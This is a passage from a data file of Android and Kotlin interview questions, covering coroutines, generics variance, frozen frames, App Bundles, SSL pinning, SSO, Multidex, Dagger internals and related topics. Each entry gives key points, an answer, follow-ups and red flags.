suspend fun loadDashboard(): Dashboard = supervisorScope {
    val price = async { api.price() }
    val stock = async { api.stock() }
    Dashboard(
        price = runCatchingNonCancel { price.await() },
        stock = runCatchingNonCancel { stock.await() },
    )
}

suspend inline fun <T> runCatchingNonCancel(block: () -> T): T? =
    try { block() } catch (e: CancellationException) { throw e } catch (e: Exception) { null }
\`\`\``,
    answer: `- \`coroutineScope\` is fail-fast (one child failing cancels parent and siblings); \`supervisorScope\`/\`SupervisorJob\` lets direct children fail independently
- Downward cancellation is unaffected — cancelling the supervisor (or its parent) still cancels its children
- Handle errors where they surface (handler or try/catch per \`launch\`, try/catch at \`.await()\`), and always rethrow \`CancellationException\``,
    followUp: `**Follow-up:** You \`launch\` a child inside \`supervisorScope\` and it throws, with no \`CoroutineExceptionHandler\` installed anywhere. What happens?
> The failure is not propagated to the parent, so it goes to the child's own handler or, with none, to the thread's uncaught-exception handler — which crashes an Android app. Supervision stops sibling cancellation; it does not catch anything.

**Follow-up:** Where do exceptions surface in each, and how do you choose fail-fast vs independent failure for parallel work?`,
    redFlags: `- Believes \`supervisorScope\` swallows exceptions automatically, with nothing more to do
- Thinks supervision also blocks downward cancellation from a cancelled parent
- Wraps independent parallel calls in \`coroutineScope\`, so one failed widget blanks the whole screen
- Catches \`Exception\` generically around suspend calls and continues, swallowing cancellation`,
  },
  {
    id: 'tech-159',
    type: 'technical',
    num: 159,
    difficulty: 'M',
    star: true,
    section: 'Kotlin',
    title: 'Explain covariance in Kotlin generics (`out`/`in`).',
    tags: [ 'kotlin', 'generics', 'variance', 'notion' ],
    related: [  ],
    keyPoints: `- Generics are invariant by default: \`List<Dog>\` is not treated as a \`List<Animal>\` even though \`Dog\` is an \`Animal\`, because the compiler can't assume the container is read-only
- \`out T\` marks a type parameter covariant: \`Producer<Dog>\` becomes assignable to \`Producer<Animal>\` — but the compiler restricts \`T\` to "out" positions only (return types), never as a function parameter, enforced at declaration time
- \`in T\` marks a type parameter contravariant: \`Consumer<Animal>\` becomes assignable to \`Consumer<Dog>\` — \`T\` is restricted to "in" positions only (function parameters), never as a return type
- Built-in examples: \`List<out E>\` is covariant (read-only, so safe), \`MutableList<E>\` stays invariant (needs \`T\` in both \`add(T)\` and \`get(): T\`), \`Comparable<in T>\` is contravariant
- Use-site variance (\`Array<out T>\`, \`Array<in T>\` at a call site) covers cases where the class itself wasn't declared with variance — Kotlin's equivalent of Java's wildcard types
- Mnemonic carried over from Java's PECS: Producer Extends → \`out\`; Consumer Super → \`in\` — if you only read \`T\` out, mark it \`out\`; if you only feed \`T\` in, mark it \`in\``,
    answer: `- \`out T\` = covariant: \`T\` may only appear in output positions, so \`Box<Sub>\` can substitute for \`Box<Super>\`
- \`in T\` = contravariant: \`T\` may only appear in input positions, so \`Box<Super>\` can substitute for \`Box<Sub>\`
- Kotlin checks this at the declaration, not just at use sites like Java wildcards; \`List\` is declared \`out\`, \`Comparable\` is declared \`in\`, and \`MutableList\` has to stay invariant since it both produces and consumes \`T\``,
    followUp: `**Follow-up:** Why can't \`MutableList<T>\` be declared \`out T\`?
> \`add(element: T)\` uses \`T\` as a parameter — an "in" position — which a covariant declaration statically forbids. The compiler rejects it right at the class declaration, not at a call site.`,
    redFlags: `- Mixes up which of \`out\`/\`in\` is which, or treats them as documentation only with no compiler enforcement`,
  },
  {
    id: 'tech-162',
    type: 'technical',
    num: 162,
    difficulty: 'M',
    star: true,
    section: 'Performance & Security',
    title: 'What is a "frozen frame" and how do you diagnose one?',
    tags: [ 'performance', 'jank', 'anr', 'notion' ],
    related: [ 'tech-9' ],
    keyPoints: `- A frozen frame is Android Vitals' term for a single frame that takes longer than 700ms to render — well past ordinary jank (a dropped frame past the ~16ms budget) but short of a full ANR (5s of blocked input)
- It reads to the user as the app momentarily hanging: touch feedback stops, animations stall, then everything catches up at once — common right after a screen transition or a heavy synchronous callback
- Typical causes: a large synchronous main-thread operation triggered by a lifecycle callback (bitmap decode, JSON parse, DB query without \`Dispatchers.IO\`), a blocking \`Binder\` call to another process, or excessive layout/measure work on a deeply nested view tree during a transition
- Diagnosis starts the same as any jank: Android Studio Profiler CPU trace or a Perfetto trace of the affected window, looking for one abnormally long main-thread slice rather than many small ones
- \`FrameMetrics\`/\`JankStats\` (Jetpack) instrument this in production, bucketing frame durations and reporting frozen-frame rate per screen — Play Console's Android Vitals surfaces the same metric aggregated across the install base, which is often the first signal a team actually sees
- Fix pattern mirrors jank fixes but targets the single worst offender: move the blocking call off main, defer non-critical \`onCreate\`/\`onResume\` work past first frame, or break one large synchronous unit of work into smaller chunks that yield back to the Looper`,
    answer: `- Treat frozen frames as their own bug class: one catastrophic stall, not general slowness
- Hunt for the single longest main-thread slice in a trace and move or defer exactly that work
- Watch the Vitals frozen-frame rate per screen so regressions are caught after release`,
    followUp: `**Follow-up:** How is a frozen frame different from an ANR in the system's eyes?
> Both are main-thread stalls measured on a continuum — a frozen frame is a slow single frame (>700ms) that still resolves on its own, while an ANR is the process staying unresponsive to input for 5s (or a broadcast for longer), triggering the OS dialog. Frozen frames are the early-warning signal before a stall escalates into an ANR.`,
    redFlags: `- Conflates a frozen frame with an ANR, or ignores the separate Android Vitals frozen-frame metric
- Jumps straight to a fix without a trace, guessing at the cause`,
  },
  {
    id: 'tech-163',
    type: 'technical',
    num: 163,
    difficulty: 'M',
    star: false,
    section: 'Engineering',
    title: 'What are Android App Bundles and why use them over APKs?',
    tags: [ 'app-bundle', 'build', 'play-store', 'notion', 'aab', 'apk', 'dynamic-delivery', 'security', 'advanced', 'palo-alto' ],
    related: [ 'tech-84', 'tech-105', 'tech-111', 'tech-114' ],
    keyPoints: `- An \`.aab\` is a publishing format, not an installable one — it bundles every density, language, and ABI resource variant plus metadata, and is uploaded to Play instead of an APK
- Play's backend uses it to run "dynamic delivery": it generates and signs per-device split APKs (base + density/language/ABI splits) on the fly, so a given install only downloads the resources that device actually needs
- The typical payoff is a meaningfully smaller download than a universal APK (Google cites ~15% on average), since a single-ABI, single-density, single-language device no longer pulls every other variant bundled together — e.g. only \`xxhdpi\` + \`arm64-v8a\` + \`en\` instead of every density, ABI and locale
- Bundles are what unlocks Play Feature Delivery: dynamic feature modules that install on-demand, conditionally, or deferred, rather than being baked into the base install — the same modularization that powers instant experiences
- You can't sideload an \`.aab\` directly; \`bundletool build-apks --bundle=app.aab --output=app.apks\` generates local device-matched split APKs for testing the same delivery Play would produce (add \`--connected-device\`, then \`bundletool install-apks\`, to install exactly what an attached device would get)
- Required for any new app on Play since August 2021 — App Signing by Google Play (Play holds/rotates the signing key) is a prerequisite, since Play needs to sign the splits it generates per device
- Trade-off: debugging split-specific issues (a resource missing on one density/ABI combination but not others) is a class of bug that a universal APK build never surfaces locally`,
    answer: `- Ship AABs — for new Play apps it isn't optional, and users get smaller downloads for free
- Enrol in Play App Signing and keep \`bundletool\` in the release checklist to reproduce what devices receive
- Use the bundle to split rarely used features into on-demand modules once the base install size matters`,
    followUp: `**Follow-up:** When do you still need a universal APK?
> For distribution outside Play — QA sideloads, enterprise MDM, other stores. \`bundletool build-apks --bundle=app.aab --mode=universal\` packs every split into one APK, giving up the per-device size win.`,
    redFlags: `- Describes an AAB as "a bigger APK" rather than an input Play turns into per-device splits
- Tests only a universal debug APK and first discovers split-specific missing-resource bugs from production reports
- Refuses to enrol in Play App Signing because they want to keep sole custody of the key — without it Play cannot sign the splits it generates`,
  },
  {
    id: 'tech-164',
    type: 'technical',
    num: 164,
    difficulty: 'M',
    star: true,
    section: 'Performance & Security',
    title: 'What is SSL pinning and how do you implement it?',
    tags: [ 'security', 'ssl-pinning', 'networking', 'notion' ],
    related: [ 'tech-165', 'sd-9', 'tech-20', 'tech-37' ],
    keyPoints: `- Standard TLS already validates that the server's certificate chains to a trusted root — pinning adds a second, app-specific check: the app also verifies the cert (or its public key) matches a value baked into the app itself
- Defeats attacks where a device trusts a rogue CA — a user-installed root cert (proxy tools like Charles/mitmproxy, or a compromised/malicious CA) that would otherwise let a man-in-the-middle present a "valid" chain
- Two pinning strategies: pin the leaf certificate (breaks the moment the cert rotates) or pin the public key (\`SPKI\` hash) of an intermediate/root in the chain — public-key pinning survives cert renewal as long as the same key is reused, and is the generally recommended approach
- OkHttp implementation: \`CertificatePinner.Builder().add("api.example.com", "sha256/AAAA...=").build()\` attached to the \`OkHttpClient\`; network security config XML (\`<pin-set>\` in \`network_security_config.xml\`) offers a manifest-driven, no-code alternative
- Operational risk is real: pin the wrong thing, or the backend rotates certs without a coordinated app update, and every pinned client hard-fails all network calls — mitigated by pinning at least two keys (current + backup/next) and setting an \`expiration\` on the pin set so an old pin doesn't outlive its rotation plan
- Pinning protects the transport layer; it does not replace server-side auth, and it's largely ineffective against an attacker with root on the device itself (they can hook the TLS stack or patch the app) — it's aimed specifically at network-position attackers`,
    answer: `- Pin when a network-position attacker is in your threat model (payments, health, auth) — not by reflex
- Pin public keys with a backup and an expiry, and agree the rotation plan with the backend before shipping
- Don't sell it as device security: it stops a proxy on the network path, not a rooted phone`,
    followUp: `**Follow-up:** What happens to existing installs if the backend rotates its certificate without warning, and the app only has the old pin?
> Every pinned request fails closed — \`SSLPeerUnverifiedException\` — until an app update ships the new pin. That's exactly why teams pin a backup key alongside the current one and stage rotations behind a deprecation window before the old pin expires.`,
    redFlags: `- Pins the leaf certificate with no backup pin and no rotation plan
- Assumes HTTPS alone stops a MITM, even on a device where a user-installed proxy CA is trusted`,
  },
  {
    id: 'tech-165',
    type: 'technical',
    num: 165,
    difficulty: 'M',
    star: false,
    section: 'Networking & Data',
    title: 'What is Protobuf and when would you choose it over JSON?',
    tags: [ 'protobuf', 'serialization', 'networking', 'notion' ],
    related: [ 'tech-18' ],
    keyPoints: `- Protocol Buffers is a binary, schema-first serialization format: you write a \`.proto\` file defining messages and field numbers, and codegen produces typed classes for every target language from the same schema
- Binary + field-number encoding (not field names) makes payloads significantly smaller and faster to parse than JSON — no text tokenizing, no key strings repeated per object
- Schema evolution is built in: fields carry stable numeric tags, so adding a new optional field is forward/backward compatible by design as long as you never reuse or renumber a tag — a much stricter contract than JSON's implicit, easy-to-break shape
- Cost: it isn't human-readable on the wire (needs the \`.proto\` schema to decode for debugging, unlike curl-and-eyeball JSON), and it adds a codegen step to the build for every consumer
- On Android it pairs naturally with gRPC (HTTP/2 streaming, bidirectional streams, strongly typed RPC contracts) rather than plain REST/Retrofit, though Retrofit does have a protobuf converter for REST-style use
- Choose JSON when: the API is public/third-party facing, human debuggability matters, payloads are small, or the team wants zero schema-build tooling — choose Protobuf when: internal service-to-service or app-to-backend traffic is high volume, low-latency, or already gRPC-based, and both ends can commit to schema discipline`,
    answer: `- Protobuf is a binary, schema-first format: a \`.proto\` file generates typed classes, and messages encode by numeric field tag instead of JSON's text keys
- It's smaller and faster to parse, with built-in forward/backward compatibility as long as tag numbers are never reused — at the cost of readability and a required codegen step
- Reach for it on high-volume internal or gRPC traffic; stick with JSON for public APIs and anything that benefits from easy human debugging`,
    followUp: `**Follow-up:** How does Protobuf keep old and new clients compatible when the schema changes?
> Every field is tagged with a permanent numeric id, not matched by name. Adding a new field is safe for old clients (they just ignore the unknown tag) as long as it's optional; the one hard rule is never reuse or repurpose a tag number, since that would corrupt data between schema versions.`,
    redFlags: `- Treats Protobuf as a drop-in JSON replacement and forgets the schema/codegen step every consumer needs
- Reuses or renumbers a field tag while "cleaning up" a \`.proto\` file, silently corrupting old clients`,
  },
  {
    id: 'tech-166',
    type: 'technical',
    num: 166,
    difficulty: 'M',
    star: true,
    section: 'Performance & Security',
    title: 'What is Single Sign-On (SSO) and how would you implement it in an Android app?',
    tags: [ 'sso', 'security', 'auth', 'notion' ],
    related: [ 'tech-164' ],
    keyPoints: `- SSO lets a user authenticate once with an identity provider (IdP) and reuse that session across multiple apps/services, instead of holding separate credentials and login flows per app
- Standard mechanism on Android: OAuth 2.0 Authorization Code flow with PKCE, run through \`AppAuth\`/Custom Tabs rather than a \`WebView\` — Custom Tabs shares the browser's cookie jar, so if the user already has an active IdP session in Chrome, the flow can skip the login screen entirely
- Why not a \`WebView\` for the auth step: it can't share session state with the browser, gives the host app a chance to intercept credentials, and Google explicitly disallows OAuth flows in embedded WebViews for sensitive scopes
- Token handling after login: exchange the authorization code for an access + refresh token pair server-side (or via PKCE without a client secret on-device), store them in \`EncryptedSharedPreferences\`/Android Keystore-backed storage, never in plain \`SharedPreferences\`
- Cross-app SSO on the same device can also go through \`AccountManager\` (shared account + auth-token caching across apps from the same publisher) or a shared backend session cookie via Custom Tabs, depending on whether the apps are first-party or third-party relative to the IdP
- Silent re-auth: a valid refresh token lets the app renew the access token without prompting the user again; when the refresh token itself expires or is revoked, fall back to the interactive flow
- Logout must be symmetric — clearing local tokens without also hitting the IdP's logout/session-revocation endpoint leaves a live session other apps can still ride on`,
    answer: `- Never build your own login UI for a third-party identity provider — hand off to the system browser via AppAuth
- Treat tokens as secrets: encrypted storage, silent refresh, server-side revocation on logout
- Test the "already signed in elsewhere" path; it's the whole point of SSO`,
    followUp: `**Follow-up:** Why is Chrome Custom Tabs specifically important for SSO, beyond just "it's a browser"?
> It shares Chrome's cookie jar and session state with the rest of the device. If the user is already signed into the IdP in their regular browser, Custom Tabs inherits that session and can skip the login prompt — a \`WebView\` starts from a blank, isolated cookie store every time.`,
    redFlags: `- Implements the OAuth login flow inside a \`WebView\` instead of Custom Tabs/AppAuth
- Stores access/refresh tokens in plain \`SharedPreferences\` with no encryption`,
  },
  {
    id: 'tech-167',
    type: 'technical',
    num: 167,
    difficulty: 'M',
    star: false,
    section: 'Engineering',
    title: 'What is Multidex and when do you need it?',
    tags: [ 'multidex', 'build', 'dex', 'notion' ],
    related: [ 'tech-163' ],
    keyPoints: `- A single classic \`.dex\` file can address at most 65,536 (2^16) methods — the "64K method limit" — because method references inside a dex use a 16-bit index; cross that and the build fails with a \`DexIndexOverflowException\` (or, before D8, \`dx\`)
- Multidex is the mechanism that splits compiled code across multiple \`.dex\` files (\`classes.dex\`, \`classes2.dex\`, ...) instead of one, so the app can exceed 64K total methods
- With \`minSdkVersion\` ≥ 21, the platform (ART) natively supports loading multiple dex files — enabling it is just \`android.defaultConfig.multiDexEnabled = true\` in Gradle, no runtime library needed
- Below API 21 (Dalvik), the runtime only loads the primary dex at startup, so you additionally need the \`androidx.multidex:multidex\` support library and either extend \`MultiDexApplication\` or call \`MultiDex.install(this)\` in \`attachBaseContext\` to patch in the secondary dex files after launch
- Practical trigger point: large apps, heavy multi-module codebases, or pulling in big third-party SDKs (Firebase, Google Play services, AWS) push past 64K quickly even with a modest first-party codebase
- Multidex is a symptom fix, not a size fix — R8/ProGuard shrinking to remove unused code/methods is the real lever on app size and startup, since more dex files also means more classloading and, pre-API-21, a real measurable app-startup cost from the runtime patching step
- Modern App Bundles interact with this too: AGP's dex splitting is automatic for API 21+ targets, so most teams today only think about Multidex explicitly when supporting a \`minSdkVersion\` below 21`,
    answer: `- A single dex file caps out at 65,536 referenceable methods; Multidex splits compiled code across several \`.dex\` files so the app can exceed that
- API 21+ (ART) supports it natively — just \`multiDexEnabled = true\`; below 21 (Dalvik) also needs the multidex support library and \`MultiDex.install()\`/\`MultiDexApplication\`
- Treat it as a symptom of a large method count, not a fix in itself — R8/ProGuard shrinking is what actually reduces size and the pre-API-21 startup cost multidex patching adds`,
    followUp: `**Follow-up:** Why does enabling Multidex sometimes make cold-start noticeably slower on old devices specifically?
> Pre-API-21, the \`MultiDex.install()\` call happens in \`attachBaseContext\`, before anything else in the app runs — it has to read and patch in every secondary dex file synchronously at process start, which is pure added latency Dalvik devices pay that ART devices with native multidex support don't.`,
    redFlags: `- Enables Multidex reflexively without knowing it's a symptom of the 64K method limit, or without trying R8 shrinking first`,
  },
  {
    id: 'tech-168',
    type: 'technical',
    num: 168,
    difficulty: 'H',
    star: true,
    section: 'Architecture',
    title: 'How does Dagger work internally?',
    tags: [ 'dagger', 'dependency-injection', 'internals', 'notion' ],
    related: [ 'tech-25', 'tech-156' ],
    keyPoints: `- Dagger is an annotation processor, not a reflection-based framework: at compile time it reads \`@Module\`, \`@Component\`, \`@Inject\`, \`@Provides\`/\`@Binds\` annotations and generates plain Java/Kotlin source implementing the wiring — there is no runtime graph traversal or reflection cost
- A \`@Component\` interface declares the graph's entry points; Dagger generates a \`DaggerXComponent\` class (a \`Builder\`/\`Factory\` plus a concrete implementation) that is the actual dependency graph, built once at app startup
- For every injectable type, Dagger generates a \`Factory\`/\`Provider\` class implementing \`get()\`, which recursively calls the factories of that type's own dependencies — the "graph" is really a tree of generated \`Factory\` objects wired together as plain constructor calls, not a data structure walked at runtime
- Missing binding or a dependency cycle is a **compile error**, not a runtime crash — the processor statically proves the graph is satisfiable before generating any code, which is Dagger's main selling point over reflection-based DI (Guice) or service locators (Koin)
- Scoping (\`@Singleton\`, custom \`@Scope\` annotations) is implemented as simple \`if (cached == null) cached = create()\` double-checked-ish caching inside the generated \`Provider\`, tied to the lifetime of whichever \`@Component\` instance holds that scope — not magic, just a cache field
- \`@Subcomponent\`s generated as nested classes hold a reference to their parent component for bindings they don't provide themselves, implementing scoped hierarchies (e.g. \`ApplicationComponent\` → \`ActivityComponent\` → \`FragmentComponent\`) as plain object composition
- Hilt sits on top of Dagger: it generates the component hierarchy and standard Android entry-point wiring (\`@AndroidEntryPoint\`, predefined \`@InstallIn\` scopes) that teams used to hand-write themselves, so Hilt's internals are Dagger's internals plus a fixed component tree`,
    answer: `- Explain Dagger as "a compiler that writes the wiring code you would have written by hand"
- When a Dagger build error appears, read it as a graph proof failure — fix the binding, don't suppress
- Treat Hilt as Dagger with a pre-agreed component tree, not a different technology`,
    followUp: `**Follow-up:** How do you get a value that only exists at runtime (the \`Application\`, a config object) into a Dagger graph?
> Declare it as an \`@BindsInstance\` parameter on the component's \`@Component.Factory\` (or \`Builder\`). The instance becomes a graph node without any module or \`@Provides\` method — this is how Hilt exposes the \`Application\` and \`@ApplicationContext\`.

**Follow-up:** What does Dagger's codegen produce for each component, and how is the graph built?`,
    redFlags: `- Thinks Dagger works via runtime reflection like some older DI frameworks
- Works around a missing-binding error by making the dependency nullable or fetching it manually`,
  },
  {
    id: 'tech-169',
    type: 'technical',
    num: 169,
    difficulty: 'M',
    star: false,
    section: 'Concurrency',
    title: 'What is a concurrent HashMap and when would you use one on Android?',
    tags: [ 'concurrency', 'concurrenthashmap', 'thread-safety', 'notion' ],
    related: [ 'tech-158' ],
    keyPoints: `- \`java.util.HashMap\` isn't thread-safe: concurrent structural modification from multiple threads (resize during a put, for instance) can corrupt internal state or even infinite-loop in older JVMs — reads racing writes give undefined results, not just stale data
- \`ConcurrentHashMap\` gives thread-safe reads and writes without requiring the caller to synchronize the whole map: it segments locking internally (bucket/bin-level locking, not one global lock like \`Collections.synchronizedMap\`), so unrelated keys can be written concurrently with real parallelism
- Reads are largely lock-free — \`get()\` doesn't block behind a writer on a different bucket — which is why it outperforms a globally \`synchronized\` map under read-heavy concurrent access
- Iteration is weakly consistent, not fail-fast: iterating while another thread mutates the map never throws \`ConcurrentModificationException\`, but the iteration may or may not reflect a concurrent change — it's a snapshot-ish view, not a guaranteed-current one
- \`putIfAbsent\`, \`computeIfAbsent\`, \`merge\` give atomic compound operations (check-then-act in one call) that a plain \`HashMap\` needs external locking to do safely — this is usually the actual reason to reach for it, not raw throughput
- On Android, real uses are narrower than they sound: an in-memory cache written from multiple coroutine dispatchers/threads (e.g. an image or network response cache keyed by URL), or a registry of active listeners/callbacks mutated from different threads — most app-level state should instead live behind \`StateFlow\`/a repository with a single writer, since reaching for \`ConcurrentHashMap\` everywhere is usually a sign the concurrency model itself needs rethinking
- Kotlin coroutines offer an alternative for the same problem: confine mutable state to a single coroutine (an actor-like pattern) or wrap access in a \`Mutex\`, which is often a cleaner fit than a raw concurrent collection inside coroutine-based code`,
    answer: `- Plain \`HashMap\` isn't thread-safe; \`ConcurrentHashMap\` gives lock-free-ish reads and fine-grained (bucket-level) locked writes instead of one global lock, so it scales far better than \`Collections.synchronizedMap\` under concurrent access
- Its real value is atomic compound operations (\`computeIfAbsent\`, \`merge\`) plus weakly-consistent iteration that never throws \`ConcurrentModificationException\`
- On Android it fits a cache or listener registry touched from multiple threads/dispatchers; for most app state, prefer a single-writer model (\`StateFlow\`, a \`Mutex\`-guarded critical section) over sprinkling concurrent collections through the codebase`,
    followUp: `**Follow-up:** If \`ConcurrentHashMap\` already handles thread safety, why would you still use a \`Mutex\` around a \`HashMap\` in coroutine code?
> \`ConcurrentHashMap\` only makes the *map itself* thread-safe for single operations — it doesn't make a multi-step sequence (read, compute, conditionally write two different keys) atomic. A \`Mutex\` around a plain map protects the whole critical section; for a single compound map operation, \`computeIfAbsent\`/\`merge\` on a \`ConcurrentHashMap\` is usually simpler and cheaper.`,
    redFlags: `- Uses \`ConcurrentHashMap\` just as a reflexive "thread safety" reflex without knowing what it actually locks (bucket-level, not global)
- Relies on \`ConcurrentModificationException\` to detect concurrent edits, which a \`ConcurrentHashMap\` iteration never throws`,
  },
  {
    id: 'tech-170',
    type: 'technical',
    num: 170,
    difficulty: 'M',
    star: false,
    section: 'Kotlin',
    title: 'Why is multiple inheritance not supported in Kotlin/Java, and what is the diamond problem?',
    tags: [ 'kotlin', 'inheritance', 'oop', 'notion', 'palo-alto' ],
    related: [  ],
    keyPoints: `- The diamond problem: class \`D\` inherits from both \`B\` and \`C\`, which both inherit from \`A\` and both override the same method from \`A\` differently — if \`D\` inherited both implementations directly, the compiler/runtime has no unambiguous rule for which one \`D\` should get
- Kotlin and Java both forbid multiple *class* inheritance for exactly this reason — \`class D : B, C\` isn't legal syntax at all — sidestepping the ambiguity by construction rather than defining a resolution rule for it
- Both languages do allow multiple *interface* inheritance, because until default methods existed, interfaces only declared contracts with no implementation to conflict over
- Java 8+ and Kotlin both now allow default/body implementations in interfaces, which reintroduces a narrower version of the diamond problem — solved by making it a compile error: if a class implements two interfaces with the same default method signature, it *must* override that method itself to disambiguate
- Kotlin's specific resolution syntax for that case is \`super<InterfaceName>.methodName()\` inside the overriding method, letting the class explicitly pick (or combine) which parent implementation to defer to
- Kotlin gets most of the practical value of "multiple inheritance" through composition-friendly features instead: interface delegation (\`class D : C by cImpl\`) forwards an interface's implementation to a held instance without inheriting from a class, avoiding the diamond entirely while still reusing implementation
- Design takeaway: this is why "favor composition over inheritance" is more than a style preference on the JVM — inheritance chains are inherently single-rooted, so shared behavior across unrelated hierarchies has to go through interfaces/delegation, not a second base class`,
    answer: `- The diamond problem: two parents override the same inherited method differently, and a child inheriting both has no unambiguous choice — so Kotlin/Java disallow multiple class inheritance outright
- Multiple interface inheritance is allowed since interfaces historically had no implementation to conflict over; default methods reintroduced a narrower version of the problem, resolved as a forced compile-time override with \`super<InterfaceName>.method()\`
- Kotlin favors composition for the same goal — interface delegation (\`by\`) reuses implementation without inheriting from a second class, sidestepping the diamond entirely`,
    followUp: `**Follow-up:** Show the actual disambiguation syntax Kotlin forces when two interfaces supply conflicting default implementations.
> \`class D : B, C { override fun foo() { super<B>.foo(); /* or super<C>.foo(), or custom logic */ } }\` — Kotlin refuses to compile until \`D\` explicitly overrides \`foo()\` and picks (or merges) an implementation via \`super<InterfaceName>.foo()\`.`,
    redFlags: `- Can't state what the diamond problem actually is, beyond "multiple inheritance is bad"
- Claims Kotlin forbids implementing two interfaces with the same default method, instead of disambiguating with \`super<Type>.method()\``,
  },
  {
    id: 'tech-171',
    type: 'technical',
    num: 171,
    difficulty: 'H',
    star: true,
    section: 'Performance & Security',
    title: 'What security measures apply when building for a regulated (e.g. healthcare) domain?',
    tags: [ 'security', 'compliance', 'hipaa', 'notion' ],
    related: [ 'tech-164', 'tech-166' ],
    keyPoints: `- Data classification first: identify what actually counts as regulated data (PHI under HIPAA, PII more broadly) versus ordinary app data — regulated fields need stricter handling end-to-end, not a blanket policy applied uniformly to everything
- Encryption at rest: no regulated field in plain \`SharedPreferences\` or an unencrypted SQLite/Room database — use \`EncryptedSharedPreferences\`/\`EncryptedFile\` (Jetpack Security) or SQLCipher-backed Room, with keys managed through Android Keystore so raw key material never lives in app memory or code
- Encryption in transit: TLS is the floor, not the ceiling — add certificate/public-key pinning for backend traffic carrying regulated data, and disable cleartext traffic entirely via \`network_security_config.xml\` (\`cleartextTrafficPermitted="false"\`)
- Minimize exposure surface: don't log regulated data (even to Logcat in debug builds — it's been the source of real HIPAA violations), strip it from crash reports/analytics payloads, and set \`FLAG_SECURE\` on screens displaying it to block screenshots and the Recents-screen thumbnail
- Session and access control: short session timeouts with re-authentication for sensitive actions, biometric/device-credential gating (\`BiometricPrompt\`) before revealing regulated data on app resume, and server-side authorization checks — client-side gating is UX, never the actual security boundary
- Auditability: regulated frameworks typically require an audit trail of who accessed what and when — that's a backend/API responsibility the client has to support by including proper identity context on every request, not something the app can fake locally
- Device posture: consider root/jailbreak and tamper detection (Play Integrity API — SafetyNet Attestation is retired) to decide whether to degrade functionality on a compromised device, and code obfuscation (R8 full mode) to raise the bar against reverse-engineering the client
- None of this is optional add-on work bolted on at the end — regulated-domain apps typically need a signed-off threat model and a compliance review (legal/security team, not just engineering) before the first regulated field is even stored`,
    answer: `- Classify what's actually regulated, then encrypt it at rest (Keystore-backed \`EncryptedSharedPreferences\`/SQLCipher) and in transit (TLS plus pinning, no cleartext)
- Minimize exposure: no regulated data in logs, crash reports, or analytics; \`FLAG_SECURE\` on screens showing it; short sessions with biometric re-auth as a UX gate, never the real security boundary
- Compliance is broader than the client: audit trails and authorization live server-side, device-tamper checks (Play Integrity) and R8 obfuscation raise the bar, and a formal security/legal review should sign off before regulated data is ever stored`,
    followUp: `**Follow-up:** Why is client-side biometric gating "UX, never the actual security boundary"?
> \`BiometricPrompt\` runs entirely on-device and can be bypassed on a compromised/rooted device or by directly calling the underlying API on a repackaged app — it's a convenience gate for legitimate users, not proof of identity to the server. The server must independently authorize every request regardless of what the client claims happened locally.`,
    redFlags: `- Treats HTTPS alone as "we're compliant" with no mention of at-rest encryption, logging discipline, or \`FLAG_SECURE\`
- Proposes handling compliance entirely in engineering with no mention of a security/legal review or an audit-trail requirement`,
  },
  {
    id: 'tech-172',
    type: 'technical',
    num: 172,
    difficulty: 'M',
    star: false,
    section: 'Engineering',
    title: 'How would you design and publish a reusable library to a Maven repo?',
    tags: [ 'gradle', 'maven', 'library', 'notion' ],
    related: [ 'tech-167' ],
    keyPoints: `- Start with API design, not build config: a public library's surface is a contract other teams compile against — keep it small and stable, mark everything not meant for external use \`internal\`, and treat any public function/class signature change as a breaking change requiring a major version bump
- Module setup: \`com.android.library\` (or \`kotlin("jvm")\` for a pure-Kotlin module) instead of \`com.android.application\`, producing an \`.aar\`/\`.jar\` rather than an installable app
- Publishing config uses the \`maven-publish\` Gradle plugin: declare a \`MavenPublication\` naming \`groupId\`/\`artifactId\`/\`version\`, wire the release build's output (\`components.release\` for an AAR) into it, and point \`repositories { maven { url = ... } }\` at the target — an internal Nexus/Artifactory for a private org library, or Maven Central (via Sonatype OSSRH) for public ones
- Semantic versioning discipline matters more for a library than an app: consumers pin a version and expect \`MAJOR.MINOR.PATCH\` to mean what it says — breaking API changes bump major, additive features bump minor, fixes bump patch
- Public/Central publishing has extra requirements beyond a private repo: GPG-signed artifacts, a published Javadoc/sources jar alongside the binary, and complete POM metadata (license, SCM URL, developer info) — Nexus/Sonatype validation will reject an incomplete POM
- Local iteration loop before ever publishing a real version: \`./gradlew publishToMavenLocal\` publishes to the local \`~/.m2\` cache so a consuming project can depend on it via \`mavenLocal()\` for fast feedback
- CI should gate a publish behind the same checks as any release: full test suite, API-compatibility check (a tool like \`kotlinx-binary-compatibility-validator\` catches accidental breaking changes to the public surface before they ship), and a tagged release triggering the actual \`publish\` task rather than every merge to main`,
    answer: `- Design the public API surface deliberately (minimal, \`internal\` by default) since consumers compile against it directly; use \`com.android.library\`/\`kotlin("jvm")\` to produce an \`.aar\`/\`.jar\`
- Configure \`maven-publish\` with a \`MavenPublication\` wired to the release component, pointed at an internal repo or Maven Central via Sonatype OSSRH for public libraries, following strict semantic versioning
- Iterate locally with \`publishToMavenLocal\`; gate real publishes in CI behind tests plus a binary-compatibility check, triggered from a tagged release rather than every merge`,
    followUp: `**Follow-up:** How do you catch an accidental breaking change to your library's public API before it ships?
> A binary-compatibility validator (e.g. Kotlin's \`binary-compatibility-validator\` plugin) snapshots the public API surface into a checked-in \`.api\` file and fails the build if a change to it isn't explicitly acknowledged — it catches an accidentally-widened visibility modifier or a changed signature that CI's functional tests wouldn't necessarily notice.`,
    redFlags: `- Publishes real versions just to try a change instead of iterating with \`publishToMavenLocal\`
- Ships breaking API changes as patch bumps`,
  },
  {
    id: 'tech-175',
    type: 'technical',
    num: 175,
    difficulty: 'H',
    star: true,
    section: 'Architecture',
    title: 'How would you build a minimal DI container?',
    tags: [ 'di', 'dagger', 'internals', 'notion' ],
    related: [ 'tech-25', 'tech-168' ],
    keyPoints: `- Core data structure: a registry (\`Map<KClass<*>, () -> Any>\`) mapping a requested type to a provider function that knows how to construct it
- Resolution: given a type, look up its provider, recursively resolve *that provider's* constructor parameters the same way — this recursive walk is what Dagger's codegen and a reflection-based container both have to do, one at compile time and one at runtime
- Constructor injection by hand: without codegen or reflection, register providers manually — \`register<UserRepository> { UserRepositoryImpl(get<ApiService>(), get<UserDao>()) }\` — this manual \`get<T>()\` inside a provider is precisely what Hilt's generated Factory classes and Koin's DSL both do for you
- How a hand-rolled container fails: a circular dependency surfaces only as a \`StackOverflowError\` from the recursive resolve, and a missing registration as a runtime \`NoSuchElementException\` — Dagger turns both into build errors and emits the resolution code as plain generated classes (how: tech-168)
